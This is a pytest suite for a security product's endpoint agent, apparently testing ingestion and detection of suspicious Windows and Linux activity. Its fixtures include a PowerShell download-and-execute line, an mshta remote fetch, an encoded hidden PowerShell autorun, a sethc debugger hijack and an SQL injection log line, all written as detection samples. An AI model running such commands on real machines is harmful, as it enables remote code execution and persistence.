"""SEER agent endpoints: heartbeat, log ingestion, inventory, downloads."""

import hashlib
import json

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app.api import agent as agent_module
from app.core.database import Base
from app.core.security import hash_password
from app.core.tenant import get_db
from app.main import app
from app.models.data_source import DataSource
from app.models.event import Event
from app.models.organization import Organization
from app.models.user import User
from tests.attack_samples import (
    NETCAT_REVERSE_SHELL_CMDLINE,
    PYTHON_REVERSE_SHELL_CMDLINE,
)

PASSWORD = "Correct-Horse-Battery-9"

SSH_FAIL = (
    "Nov 29 10:00:0{n} web-01 sshd[1234]: Failed password for invalid user "
    "admin from 203.0.113.9 port 4000{n} ssh2"
)
NGINX_LINE = (
    '198.51.100.20 - - [29/Nov/2026:10:00:01 +0000] '
    '"GET /index.php?id=1%20union%20select%20password%20from%20users HTTP/1.1" '
    '200 512 "-" "sqlmap/1.7"'
)


@pytest.fixture
def env(monkeypatch):
    engine = create_engine(
        "sqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.drop_all(bind=engine)
    Base.metadata.create_all(bind=engine)
    Session = sessionmaker(bind=engine, autoflush=False, autocommit=False)

    seed = Session()
    for tag in ("a", "b"):
        org = Organization(name=f"Org {tag}", slug=f"org-{tag}")
        seed.add(org)
        seed.flush()
        seed.add(User(
            organization_id=org.id, email=f"admin@{tag}.test",
            password_hash=hash_password(PASSWORD), role="ORG_ADMIN", is_active=True,
        ))
    seed.commit()
    seed.close()

    def override_db():
        session = Session()
        try:
            yield session
        finally:
            session.close()

    app.dependency_overrides[get_db] = override_db

    # Background detection opens its own session; keep it off in these tests.
    monkeypatch.setattr(agent_module, "run_post_ingest", lambda *a, **k: None)

    client = TestClient(app)

    def admin(tag):
        token = client.post(
            "/api/v1/auth/login",
            data={"username": f"admin@{tag}.test", "password": PASSWORD},
        ).json()["access_token"]
        return {"Authorization": f"Bearer {token}"}

    yield client, admin, Session
    app.dependency_overrides.clear()


def add_device(client, headers, product="seer_agent", name="web-01"):
    response = client.post(
        "/api/v1/data-sources/", headers=headers,
        json={"product": product, "name": name, "hostname": "web-01.example.com"},
    )
    assert response.status_code == 201, response.text
    return response.json()


def key(device):
    return {"X-SEER-API-Key": device["api_key"]}


def lines_payload(kind, lines, prefix="f1"):
    return {"batches": [{
        "source_type": kind,
        "records": [{"log": line, "id": f"{prefix}:{index}"} for index, line in enumerate(lines)],
    }]}


def test_seer_agent_is_a_listed_product(env):
    client, admin, _ = env
    products = client.get("/api/v1/data-sources/products", headers=admin("a")).json()
    assert any(p["id"] == "seer_agent" and p["source_type"] == "agent" for p in products)


def test_heartbeat_records_host_and_marks_the_device_alive(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))
    assert device["last_heartbeat_at"] is None

    response = client.post("/api/v1/agent/heartbeat", headers=key(device), json={
        "version": "0.1.0", "hostname": "web-01", "os": "Ubuntu 24.04", "arch": "amd64",
        "watching": [{"kind": "linux_syslog", "path": "/var/log/auth.log"}],
    })
    assert response.status_code == 200, response.text
    assert response.json()["interval_seconds"] == 30

    shown = client.get(f"/api/v1/data-sources/{device['id']}", headers=admin("a")).json()
    assert shown["last_heartbeat_at"] is not None
    assert shown["last_test_at"] is not None
    assert shown["agent_info"]["os"] == "Ubuntu 24.04"
    assert shown["agent_info"]["watching"][0]["path"] == "/var/log/auth.log"


def test_agent_logs_become_events_with_device_and_hostname(env):
    client, admin, Session = env
    device = add_device(client, admin("a"))

    payload = lines_payload("linux_syslog", [SSH_FAIL.format(n=i) for i in range(3)])
    response = client.post("/api/v1/agent/ingest", headers=key(device), json=payload)
    assert response.status_code == 200, response.text
    assert response.json()["stored"] == 3

    web = client.post(
        "/api/v1/agent/ingest", headers=key(device),
        json=lines_payload("web_access", [NGINX_LINE], prefix="f2"),
    )
    assert web.json()["stored"] == 1

    db = Session()
    events = db.query(Event).order_by(Event.id).all()
    assert len(events) == 4
    assert {e.data_source_id for e in events} == {device["id"]}

    web_event = [e for e in events if e.source == "web"][0]
    assert web_event.hostname == "web-01.example.com"
    assert web_event.agent_name == "web-01"
    assert web_event.event_type == "web_attack"

    shown = client.get(f"/api/v1/data-sources/{device['id']}", headers=admin("a")).json()
    assert shown["events_received"] == 4
    db.close()


def test_resending_a_batch_creates_no_duplicates_but_identical_lines_are_kept(env):
    client, admin, Session = env
    device = add_device(client, admin("a"))

    same_line = SSH_FAIL.format(n=1)
    payload = lines_payload("linux_syslog", [same_line, same_line])

    first = client.post("/api/v1/agent/ingest", headers=key(device), json=payload).json()
    assert first["stored"] == 2  # same text, different file offsets

    again = client.post("/api/v1/agent/ingest", headers=key(device), json=payload).json()
    assert again["stored"] == 0
    assert again["duplicates"] == 2

    db = Session()
    assert db.query(Event).count() == 2
    db.close()


def test_agent_cannot_send_other_log_types(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    # "windows" is allowed: the Windows agent sends Event Log records.
    for kind in ("firewall", "email", "generic"):
        response = client.post(
            "/api/v1/agent/ingest", headers=key(device),
            json=lines_payload(kind, ["x"]),
        )
        assert response.status_code == 403, kind


def test_only_agent_keys_work_on_agent_endpoints(env):
    client, admin, _ = env
    other = add_device(client, admin("a"), product="linux_server", name="syslog-box")

    for path, body in (
        ("/api/v1/agent/heartbeat", {"version": "x"}),
        ("/api/v1/agent/ingest", lines_payload("linux_syslog", ["x"])),
    ):
        assert client.post(path, headers=key(other), json=body).status_code == 403

    assert client.post("/api/v1/agent/heartbeat", json={"version": "x"}).status_code == 401
    assert client.post(
        "/api/v1/agent/heartbeat", headers={"X-SEER-API-Key": "nonsense"},
        json={"version": "x"},
    ).status_code == 401


def test_agent_key_cannot_be_used_on_the_generic_ingest_endpoint(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    response = client.post(
        "/api/v1/ingest/linux_syslog", headers=key(device),
        content=SSH_FAIL.format(n=1), 
    )
    assert response.status_code == 403


def test_revoked_agent_is_refused(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))
    client.post(f"/api/v1/data-sources/{device['id']}/revoke", headers=admin("a"))

    assert client.post(
        "/api/v1/agent/heartbeat", headers=key(device), json={"version": "x"}
    ).status_code == 401


def test_events_land_in_the_keys_own_organization(env):
    client, admin, Session = env
    device_a = add_device(client, admin("a"), name="a-box")
    device_b = add_device(client, admin("b"), name="b-box")

    client.post("/api/v1/agent/ingest", headers=key(device_a),
                json=lines_payload("linux_syslog", [SSH_FAIL.format(n=1)]))

    db = Session()
    orgs = {e.tenant_id for e in db.query(Event).all()}
    assert len(orgs) == 1
    assert client.get("/api/v1/events/", headers=admin("b")).json() == []
    db.close()


def test_malformed_and_oversized_requests_are_refused(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    assert client.post("/api/v1/agent/ingest", headers=key(device), json={}).status_code == 400
    assert client.post(
        "/api/v1/agent/ingest", headers=key(device),
        content=b"not json", 
    ).status_code == 400

    too_many = lines_payload("linux_syslog", ["x"] * 2000)
    assert client.post("/api/v1/agent/ingest", headers=key(device), json=too_many).status_code == 413

    junk = {"batches": [{"source_type": "linux_syslog",
                         "records": ["plain string", {"log": 5, "id": "x"}, {"log": "ok"}]}]}
    response = client.post("/api/v1/agent/ingest", headers=key(device), json=junk)
    assert response.status_code == 200
    assert response.json()["rejected"] == 3
    assert response.json()["stored"] == 0


def test_inventory_is_stored_and_counted(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    response = client.post("/api/v1/agent/inventory", headers=key(device), json={
        "manager": "dpkg", "os_id": "ubuntu", "os_version": "24.04",
        "packages": [{"name": "openssl", "version": "3.0.13-0ubuntu3.4"},
                     {"name": "nginx", "version": "1.24.0-2ubuntu7"}],
    })
    assert response.status_code == 200, response.text
    assert response.json()["packages"] == 2

    shown = client.get(f"/api/v1/data-sources/{device['id']}", headers=admin("a")).json()
    assert shown["package_count"] == 2
    assert shown["inventory_at"] is not None

    bad = client.post("/api/v1/agent/inventory", headers=key(device), json={
        "manager": "dpkg", "packages": [{"name": "", "version": "1"}]})
    assert bad.status_code == 422


def test_download_endpoints(env, tmp_path, monkeypatch):
    client, _, _ = env
    monkeypatch.setattr(agent_module, "DIST_DIR", tmp_path)
    monkeypatch.setattr(agent_module, "AGENT_DIR", tmp_path)

    # Nothing built yet
    assert client.get("/api/v1/agent/download/linux-amd64").status_code == 404
    assert client.get("/api/v1/agent/download/windows-amd64").status_code == 404

    binary = b"\x7fELF-fake-agent"
    (tmp_path / "seer-agent-linux-amd64").write_bytes(binary)
    (tmp_path / "install.sh").write_text("#!/bin/sh\necho hi\n")

    got = client.get("/api/v1/agent/download/linux-amd64")
    assert got.status_code == 200 and got.content == binary

    checksum = client.get("/api/v1/agent/download/linux-amd64.sha256").text
    assert checksum.startswith(hashlib.sha256(binary).hexdigest())

    assert client.get("/api/v1/agent/install.sh").text.startswith("#!/bin/sh")


# ---------------------------------------------------------
# Windows agent
# ---------------------------------------------------------


def windows_event(record_id, event_id, channel, data, computer="FINANCE-PC"):
    """An event exactly as the Windows agent's collector sends it."""
    return {
        "log": json.dumps({
            "EventID": event_id, "Channel": channel, "Computer": computer,
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "TimeCreated": "2026-12-12T10:15:30.1234567Z",
            "EventRecordID": str(record_id), "EventData": data,
        }),
        "id": f"w:{channel}:{record_id}",
    }


def windows_payload(*events):
    return {"batches": [{"source_type": "windows", "records": list(events)}]}


def test_windows_agent_events_are_stored_and_judged(env):
    client, admin, Session = env
    device = add_device(client, admin("a"), name="finance-pc")

    response = client.post("/api/v1/agent/ingest", headers=key(device), json=windows_payload(
        windows_event(101, 4625, "Security", {
            "TargetUserName": "alice", "IpAddress": "203.0.113.9", "LogonType": "3",
        }),
        windows_event(7, 4104, "Microsoft-Windows-PowerShell/Operational", {
            "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')",
        }),
    ))
    assert response.status_code == 200, response.text
    assert response.json()["stored"] == 2

    db = Session()
    events = {e.event_type: e for e in db.query(Event).all()}
    assert events["authentication_failure"].source_ip == "203.0.113.9"
    assert events["authentication_failure"].username == "alice"
    assert events["authentication_failure"].data_source_id == device["id"]
    assert events["powershell_script_block"].severity == 4

    from app.models.alert import Alert
    titles = [a.title.lower() for a in db.query(Alert).all()]
    assert any("download" in t for t in titles), titles


def test_windows_events_resent_after_a_network_error_are_not_duplicated(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))
    payload = windows_payload(windows_event(55, 4625, "Security", {"TargetUserName": "bob"}))

    first = client.post("/api/v1/agent/ingest", headers=key(device), json=payload).json()
    again = client.post("/api/v1/agent/ingest", headers=key(device), json=payload).json()

    assert first["stored"] == 1
    assert again["stored"] == 0 and again["duplicates"] == 1


def test_malformed_windows_records_are_rejected_not_fatal(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    response = client.post("/api/v1/agent/ingest", headers=key(device), json=windows_payload(
        {"log": "not json", "id": "w:1"},
        {"log": "[1, 2]", "id": "w:2"},
        {"log": json.dumps({"x": "y" * (70 * 1024)}), "id": "w:3"},
        windows_event(9, 4625, "Security", {"TargetUserName": "carol"}),
    ))
    body = response.json()
    assert response.status_code == 200
    assert body["stored"] == 1 and body["rejected"] == 3


def test_windows_installer_and_binary_are_served(env, tmp_path, monkeypatch):
    client, _, _ = env
    monkeypatch.setattr(agent_module, "DIST_DIR", tmp_path)
    monkeypatch.setattr(agent_module, "AGENT_DIR", tmp_path)

    (tmp_path / "install.ps1").write_text("# SEER Windows installer\n")
    (tmp_path / "seer-agent-windows-amd64").write_bytes(b"MZ-fake-exe")

    assert client.get("/api/v1/agent/install.ps1").text.startswith("# SEER Windows installer")

    got = client.get("/api/v1/agent/download/windows-amd64")
    assert got.status_code == 200 and got.content == b"MZ-fake-exe"
    assert 'seer-agent-windows-amd64.exe' in got.headers["content-disposition"]


# ---------------------------------------------------------
# Network telemetry
# ---------------------------------------------------------

from app.services.ingestion.adapters.agent_telemetry import AgentTelemetryAdapter  # noqa: E402

adapter = AgentTelemetryAdapter()


def observation(kind, data, n=1):
    return {"id": f"t:{kind}:{n}", "type": kind, "time": "2026-11-29T10:00:00Z", "data": data}


def parse(kind, data):
    return adapter.parse(observation(kind, data))


def test_shell_connecting_to_the_internet_is_a_reverse_shell():
    event = parse("network_connection", {
        "proto": "tcp", "local_ip": "10.0.0.5", "local_port": 40000,
        "remote_ip": "45.33.32.156", "remote_port": 4444,
        "process": "bash", "pid": 4242, "exe": "/usr/bin/bash", "user": "www-data",
        "state": "established",
    })
    assert event.signal.rule == "endpoint:reverse_shell"
    assert event.signal.severity == 5
    assert event.destination_ip == "45.33.32.156" and event.username == "www-data"


def test_netcat_and_dev_tcp_are_also_reverse_shell_indicators():
    for process, cmdline in (("nc", NETCAT_REVERSE_SHELL_CMDLINE),
                             ("python3", PYTHON_REVERSE_SHELL_CMDLINE)):
        event = parse("network_connection", {
            "remote_ip": "45.33.32.156", "remote_port": 4444,
            "process": process, "cmdline": cmdline,
        })
        assert event.signal and event.signal.rule == "endpoint:reverse_shell", process


def test_program_from_a_temp_folder_calling_out_is_flagged():
    event = parse("network_connection", {
        "remote_ip": "185.199.108.153", "remote_port": 8081,
        "process": "kworkerds", "exe": "/tmp/.x/kworkerds",
    })
    assert event.signal.rule == "endpoint:temp_program_network"


def test_normal_connections_and_private_destinations_raise_no_signal():
    web = parse("network_connection", {
        "remote_ip": "93.184.216.34", "remote_port": 443,
        "process": "curl", "exe": "/usr/bin/curl",
    })
    assert web.signal is None and web.severity == 1

    internal = parse("network_connection", {
        "remote_ip": "10.0.0.9", "remote_port": 5432,
        "process": "bash", "exe": "/tmp/x",
    })
    assert internal.signal is None

    assert parse("network_connection", {
        "remote_ip": "not-an-ip", "remote_port": 1, "process": "bash",
    }).signal is None


def test_a_connection_attempt_is_marked_as_an_attempt():
    event = parse("network_connection", {
        "remote_ip": "45.33.32.156", "remote_port": 4444, "process": "bash", "state": "attempt",
    })
    assert event.outcome == "attempt" and "tried to connect" in event.message


def test_new_listener_severity_and_suspicious_listener():
    normal = parse("listening_port_opened", {
        "proto": "tcp", "address": "127.0.0.1", "port": 5432, "process": "postgres", "exe": "/usr/lib/postgresql/16/bin/postgres",
    })
    assert normal.signal is None and normal.severity == 2

    exposed = parse("listening_port_opened", {
        "proto": "tcp", "address": "0.0.0.0", "port": 9000, "process": "node", "exe": "/srv/app/node",
    })
    assert exposed.signal is None and exposed.severity == 3

    bind_shell = parse("listening_port_opened", {
        "proto": "tcp", "address": "0.0.0.0", "port": 31337, "process": "nc", "exe": "/usr/bin/nc",
    })
    assert bind_shell.signal.rule == "endpoint:suspicious_listener"

    temp = parse("listening_port_opened", {
        "proto": "tcp", "address": "0.0.0.0", "port": 7000, "process": "a.out", "exe": "/dev/shm/a.out",
    })
    assert temp.signal and "temporary folder" in temp.signal.title


def test_gateway_change_is_a_man_in_the_middle_signal_with_the_shared_rule_name():
    event = parse("arp_gateway_changed", {
        "gateway_ip": "192.0.2.1", "old_mac": "02:fc:00:00:00:05", "new_mac": "de:ad:be:ef:00:01",
    })
    assert event.event_type == "arp_spoofing"
    assert event.signal.rule == "mitm:arp_spoofing" and event.signal.severity == 5
    assert "T1557.002" in event.signal.mitre_techniques


def test_malformed_observations_are_ignored():
    assert adapter.parse("text") is None
    assert adapter.parse({"type": "unknown", "data": {}}) is None
    assert adapter.parse({"type": "network_connection", "data": "x"}) is None


def telemetry_payload(records):
    return {"batches": [{"source_type": "agent_telemetry", "records": records}]}


def test_telemetry_is_stored_alerted_once_and_attributed_to_the_device(env):
    client, admin, Session = env
    device = add_device(client, admin("a"))

    records = [
        observation("network_connection", {
            "remote_ip": "45.33.32.156", "remote_port": 4444, "process": "bash",
            "pid": 31, "exe": "/usr/bin/bash", "user": "www-data", "proto": "tcp",
        }, n=1),
        observation("network_connection", {
            "remote_ip": "45.33.32.156", "remote_port": 4445, "process": "bash",
            "pid": 32, "exe": "/usr/bin/bash", "user": "www-data", "proto": "tcp",
        }, n=2),
        observation("listening_port_opened", {
            "proto": "tcp", "address": "0.0.0.0", "port": 8081, "process": "app", "exe": "/srv/app",
        }, n=3),
    ]
    response = client.post("/api/v1/agent/ingest", headers=key(device), json=telemetry_payload(records))
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["stored"] == 3 and body["rejected"] == 0

    db = Session()
    events = db.query(Event).order_by(Event.id).all()
    assert {e.data_source_id for e in events} == {device["id"]}
    assert all(e.hostname == "web-01.example.com" for e in events)

    from app.models.alert import Alert
    alerts = db.query(Alert).all()
    assert len(alerts) == 1, "two reverse-shell connections from one host are one alert"
    assert alerts[0].rule_name == "agent_telemetry:endpoint:reverse_shell"
    db.close()

    # Re-sending creates nothing new
    again = client.post("/api/v1/agent/ingest", headers=key(device), json=telemetry_payload(records)).json()
    assert again["stored"] == 0 and again["duplicates"] == 3


def test_gateway_change_raises_one_critical_alert(env):
    client, admin, Session = env
    device = add_device(client, admin("a"))

    records = [observation("arp_gateway_changed", {
        "gateway_ip": "192.0.2.1", "old_mac": "02:fc:00:00:00:05", "new_mac": "de:ad:be:ef:00:01",
    })]
    assert client.post("/api/v1/agent/ingest", headers=key(device), json=telemetry_payload(records)).json()["stored"] == 1

    from app.models.alert import Alert
    db = Session()
    alert = db.query(Alert).one()
    assert alert.severity == 5 and "man-in-the-middle" in alert.title
    db.close()


def test_telemetry_with_unknown_type_or_oversized_data_is_rejected(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    records = [
        {"id": "1", "type": "run_shell", "data": {"cmd": "id"}},
        {"id": "2", "type": "network_connection", "data": {"blob": "x" * 9000}},
        {"id": "3", "type": "network_connection", "data": "not a dict"},
        {"type": "network_connection", "data": {}},
        "garbage",
    ]
    response = client.post("/api/v1/agent/ingest", headers=key(device), json=telemetry_payload(records)).json()
    assert response["stored"] == 0 and response["rejected"] == 5


def test_heartbeat_carries_listening_ports_and_attribution(env):
    client, admin, _ = env
    device = add_device(client, admin("a"))

    response = client.post("/api/v1/agent/heartbeat", headers=key(device), json={
        "version": "0.2.0", "attribution": "partial", "telemetry_dropped": 3,
        "listeners": [
            {"proto": "tcp", "address": "0.0.0.0", "port": 22, "user": "root", "process": "sshd"},
            {"proto": "tcp", "address": "127.0.0.1", "port": 5432},
        ],
    })
    assert response.status_code == 200, response.text

    shown = client.get(f"/api/v1/data-sources/{device['id']}", headers=admin("a")).json()
    assert shown["agent_info"]["attribution"] == "partial"
    assert [item["port"] for item in shown["agent_info"]["listeners"]] == [22, 5432]

    too_many = [{"proto": "tcp", "address": "0.0.0.0", "port": n} for n in range(201)]
    assert client.post("/api/v1/agent/heartbeat", headers=key(device),
                       json={"version": "x", "listeners": too_many}).status_code == 422


# ---------------------------------------------------------
# Windows network telemetry (the agent's Sysmon-3 equivalent)
# ---------------------------------------------------------


def win_connection(process, exe, remote="45.33.32.156", port=443, cmdline="", user="CORP\\bob"):
    return parse("network_connection", {
        "process": process, "pid": 4120, "exe": exe, "cmdline": cmdline, "user": user,
        "proto": "tcp", "local_ip": "192.168.1.20", "local_port": 50321,
        "remote_ip": remote, "remote_port": port, "state": "established",
    })


def test_cmd_owning_an_internet_connection_is_a_reverse_shell():
    event = win_connection("cmd.exe", r"C:\Windows\System32\cmd.exe", port=4444)
    assert event.signal.rule == "endpoint:reverse_shell" and event.severity == 5
    assert event.username == "CORP\\bob"


def test_windows_tools_attackers_abuse_calling_out_are_flagged():
    for name in ("mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe", "msbuild.exe"):
        event = win_connection(name, rf"C:\Windows\System32\{name}")
        assert event.signal is not None and event.signal.rule == "endpoint:lolbin_network", name
        assert event.severity == 4


def test_powershell_calling_out_is_medium_and_high_when_hidden_or_encoded():
    plain = win_connection("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                           cmdline="powershell.exe Install-Module PSReadLine")
    assert plain.signal.rule == "endpoint:powershell_network" and plain.severity == 3

    hidden = win_connection("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                            cmdline="powershell.exe -nop -w hidden -enc SQBFAFgA")
    assert hidden.severity == 4


def test_programs_in_public_or_temp_folders_calling_out():
    public = win_connection("update.exe", r"C:\Users\Public\update.exe")
    assert public.signal.rule == "endpoint:temp_program_network" and public.severity == 4

    temp = win_connection("setup.exe", r"C:\Users\bob\AppData\Local\Temp\7zS1A2B\setup.exe")
    assert temp.signal is not None and temp.severity == 3


def test_ordinary_windows_traffic_stays_quiet():
    for process, exe in (
        ("chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
        ("ms-teams.exe", r"C:\Program Files\WindowsApps\MSTeams\ms-teams.exe"),
        ("svchost.exe", r"C:\Windows\System32\svchost.exe"),
    ):
        assert win_connection(process, exe).signal is None, process

    # PowerShell talking to a machine on the local network is administration.
    assert win_connection("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                          remote="192.168.1.10").signal is None


def test_powershell_listening_on_a_port_is_a_bind_shell():
    event = parse("listening_port_opened", {
        "process": "powershell.exe", "pid": 8800, "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "proto": "tcp", "address": "0.0.0.0", "port": 9001, "user": "CORP\\bob",
    })
    assert event.signal.rule == "endpoint:suspicious_listener"


# ---------------------------------------------------------
# Windows persistence (the agent's Sysmon 11-13 / Autoruns equivalent)
# ---------------------------------------------------------


def win_persistence(category, path, command="", target="", change="added"):
    return parse("persistence_change", {
        "platform": "windows", "category": category, "change": change,
        "path": path, "command": command, "target": target or command,
    })


RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"


def test_encoded_powershell_in_an_autorun_is_flagged():
    event = win_persistence("registry_autorun", RUN + r"\Updater",
                            "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")
    assert event.signal.rule == "persistence:suspicious_command" and event.severity >= 4
    assert "T1547.001" in event.signal.mitre_techniques


def test_system_hijacks_are_critical():
    sticky = win_persistence(
        "registry_autorun",
        r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger",
        r"C:\Windows\System32\cmd.exe", change="added")
    assert sticky.signal.rule == "persistence:system_hijack" and sticky.severity == 5

    shell = win_persistence("registry_autorun", r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell",
                            r"explorer.exe, C:\Users\Public\svc.exe", change="modified")
    assert shell.severity == 5


def test_autoruns_graded_by_where_the_program_lives():
    public = win_persistence("registry_autorun", RUN + r"\Helper", r"C:\Users\Public\helper.exe")
    assert public.signal.rule == "persistence:autorun_from_abused_folder" and public.severity == 4

    appdata = win_persistence("registry_autorun", RUN + r"\Chat", r"C:\Users\bob\AppData\Local\Chat\chat.exe")
    assert appdata.signal.rule == "persistence:new_autorun" and appdata.severity == 3

    # A normal install: recorded, no alert.
    installed = win_persistence("registry_autorun", RUN + r"\Acrobat",
                                r'"C:\Program Files\Adobe\Acrobat\acrotray.exe"',
                                target=r"C:\Program Files\Adobe\Acrobat\acrotray.exe")
    assert installed.signal is None and installed.event_type == "persistence_change"

    # Defender's own platform lives in ProgramData\Microsoft.
    defender = win_persistence("windows_service", r"HKLM\SYSTEM\CurrentControlSet\Services\WinDefend",
                               r'"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"',
                               target=r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe")
    assert defender.signal is None


def test_a_service_from_a_users_folder_is_high():
    event = win_persistence("windows_service", r"HKLM\SYSTEM\CurrentControlSet\Services\WinSync",
                            r"C:\Users\bob\AppData\Roaming\winsync.exe",
                            target=r"C:\Users\bob\AppData\Roaming\winsync.exe")
    assert event.signal.rule == "persistence:new_autorun" and event.severity == 4


def test_scheduled_task_running_mshta_from_the_web():
    event = win_persistence("scheduled_task", r"\Updater", "mshta.exe http://198.51.100.9/a.hta", target="mshta.exe")
    assert event.signal.rule == "persistence:suspicious_command" and event.severity >= 4


def test_startup_folder_items():
    program = win_persistence("startup_folder",
                              r"C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.exe",
                              target=r"C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.exe")
    assert program.signal.rule == "persistence:startup_folder" and program.severity == 4

    shortcut = win_persistence("startup_folder",
                               r"C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Notes.lnk",
                               target=r"C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Notes.lnk")
    assert shortcut.severity == 3


def test_removed_persistence_is_recorded_quietly():
    event = win_persistence("registry_autorun", RUN + r"\Old", change="removed")
    assert event.signal is None and event.severity == 1


def test_executables_dropped_in_public_folders():
    masked = parse("file_integrity_change", {
        "platform": "windows", "category": "dropped_executable", "change": "added",
        "path": r"C:\Users\Public\invoice.pdf.exe",
    })
    assert masked.signal.rule == "masqueraded_file_dropped" and masked.severity == 4

    plain = parse("file_integrity_change", {
        "platform": "windows", "category": "dropped_executable", "change": "added",
        "path": r"C:\Users\Public\Libraries\tool.exe",
    })
    assert plain.signal.rule == "suspicious_file_drop"


def test_hosts_file_change_is_flagged():
    event = parse("file_integrity_change", {
        "platform": "windows", "category": "hosts", "change": "modified",
        "path": r"C:\Windows\System32\drivers\etc\hosts", "snippet": "10.66.6.6 login.mybank.com",
    })
    assert event.signal is not None and event.severity == 3
